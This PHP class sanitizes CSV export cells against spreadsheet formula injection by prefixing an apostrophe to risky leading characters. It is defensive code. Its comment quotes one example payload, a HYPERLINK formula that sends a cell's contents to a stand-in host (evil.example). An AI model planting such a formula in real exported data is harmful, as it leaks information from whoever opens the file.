<?php

declare(strict_types=1);

namespace App\Support\Reports;

/**
 * Neutralizes spreadsheet formula injection ("CSV injection") in exported
 * cells. Excel, Numbers and Google Sheets run a cell starting with = + - @
 * (or a leading tab/carriage return) as a formula, and exported cells hold
 * text other people typed: a student's name, a school, a feedback comment.
 * A name like =HYPERLINK("https://evil.example?"&A1,"Click") would run on
 * the Event Manager's machine when they open the download.
 *
 * Such text gets a leading apostrophe (OWASP's recommendation), which the
 * spreadsheet shows as plain text. Real numbers, including negative amounts
 * like -30.00 and ints/floats, are left alone so totals still add up.
 */
final class CsvCell
{
    private const TRIGGERS = ['=', '+', '-', '@', "\t", "\r"];

    public static function safe(mixed $value): mixed
    {
        if (! is_string($value) || $value === '' || ! in_array($value[0], self::TRIGGERS, true)) {
            return $value;
        }

        if (preg_match('/^[-+]?\d+(\.\d+)?$/', $value) === 1) {
            return $value;
        }

        return "'".$value;
    }

    /**
     * @template TKey of array-key
     *
     * @param  array<TKey, mixed>  $row
     * @return array<TKey, mixed>
     */
    public static function row(array $row): array
    {
        return array_map(self::safe(...), $row);
    }
}
